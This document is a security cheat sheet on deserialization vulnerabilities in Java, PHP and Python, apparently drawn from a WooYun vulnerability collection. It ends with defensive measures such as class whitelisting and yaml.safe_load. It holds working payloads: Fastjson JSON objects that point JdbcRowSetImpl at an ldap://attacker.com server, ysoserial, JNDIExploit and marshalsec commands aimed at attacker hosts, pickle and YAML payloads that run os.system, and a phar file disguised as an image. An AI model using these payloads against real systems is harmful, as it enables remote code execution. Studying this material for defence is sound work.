# Web Security – Deserialization Vulnerabilities

> Source: WooYun Vulnerability Database | Extracted from web-injection.md

## V. Deserialization Vulnerabilities

### 5.1 The Nature of the Vulnerability

```
Serialized data(unlikelihood) -> Deserialization function-> Object reconstruction triggers magic methods/callbacks-> Execution of malicious logic
```

**Core formula**: Deserialization RCE = controllable serialized input + dangerous class present in the classpath/scope + reachable exploitation chain (Gadget Chain)

### 5.2 Java Deserialization

**Inspection Mark**

```
Binary stream: AC ED 00 05 (hexHead)
Base64:   rO0AB (Encoded header)
Common locations: cookies, ViewState, JMX, RMI, the T3 protocol, and the HTTP body
```

**Use the Chain Speed Checker**

| Usage Chain | Dependency Library | Trigger Method | Tool |
|--------|--------|----------|------|
| Commons-Collections | commons-collections 3.x/4.x | InvokerTransformer | ysoserial |
| Spring | spring-core + spring-beans | MethodInvokeTypeProvider | ysoserial |
| Fastjson | fastjson <1.2.68 | `@type` autoType | Manual/custom tool |
| Jackson | jackson-databind | Polymorphic deserialization | ysoserial |
| JNDI injection | JDK <8u191 | LDAP/RMI remote class loading | JNDIExploit/marshalsec |

**Classic Fastjson Payload**

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com:1389/Exploit","autoCommit":true}

// 1.2.47 Cache Bypassing
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/","autoCommit":true}}
```

**toolchain**

```bash
# ysoserial payload generation
java -jar ysoserial.jar CommonsCollections1 "whoami" | base64

# JNDI Injection Service
java -jar JNDIExploit.jar -i attacker_ip

# Marshalsec launches malicious LDAP/RMI attacks.
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://attacker/#Exploit"
```

### 5.3 PHP Deserialization

**Inspection Mark**

```
form: O:4:"User":2:{s:4:"name";s:5:"admin";s:3:"age";i:25;}
Key functions: unserialize(), phar://Protocol trigger
```

The**magic method utilizes the chain**

| Method | Triggering Moment | Mode of Utilization |
|------|----------|----------|
| `__wakeup` | When ` unserialize` is called | Attribute overriding → hazardous operation |
| `__destruct` | When the object is destroyed | File deletion/file writing/command execution |
| `__toString` | The object is used as a string | It is concatenated into a dangerous function |
| `__call` | Calling a non-existent method | Chain-call bridge |

**Approach to Constructing POP Chains**

```
1. Finding the entry point: methods that call the `$this->xxx` property within `__wakeup()` or `__destruct()`
2. Bridge pattern: Linking to other classes via __toString(), __call(), and __get().
3. Target: Exploiting dangerous functions such as `system()`, `eval()`, and `file_put_contents()`.
4. Structure: Control attribute values to ensure that the link remains fully connected.
```

**Phar deserialization (no unserialize call required)**

```php
// The file operation function triggers Phar: // deserialization
file_exists('phar://upload/evil.phar');
is_dir('phar://upload/evil.jpg');      // Disguised as an image file extension
```

### 5.4 Python Deserialization

**hazard function**

```python
import pickle, yaml, marshal

# pickle – the most common
pickle.loads(data)      # Deserialization
pickle.load(file)       # Deserializing the file

# YAML – requires a Loader
yaml.load(data)         # Default: insecure (older versions)
yaml.load(data, Loader=yaml.FullLoader)  # Load limiting

# marshal-bytecode level
marshal.loads(data)     # Loading code objects
```

**pickle RCE Payload**

```python
import pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('whoami',))

payload = pickle.dumps(Exploit())
# Equivalent manual construction:
# pickle.loads(b"cos\nsystem\n(S'whoami'\ntR.")
```

**yaml RCE Payload**

```yaml
!!python/object/apply:os.system ['whoami']
# perhaps
!!python/object/new:subprocess.check_output [['whoami']]
```

### 5.5 Defensive Measures

```java
// Java: Whitelist filtering for ObjectInputStream
ObjectInputStream ois = new ObjectInputStream(input) {
    @Override protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
        if (!allowedClasses.contains(desc.getName())) throw new InvalidClassException("Blocked: " + desc.getName());
        return super.resolveClass(desc);
    }
};
```

-**Java**: Upgrade the components (Fastjson/Jackson/Commons-Collections), disable autoType, and use a whitelist-based deserialization filter.
-**PHP**: Avoid using `unserialize` to process user input; use `json_decode` as an alternative; disable the Phar:// protocol.
-**Python**: Use `yaml.safe_load` instead of `yaml.load`; prohibit using pickle to process untrusted data; use JSON.
-**General**: Avoid transmitting data in native serialization formats; uniformly use JSON; implement signing/HMAC verification at the deserialization entry point.

---

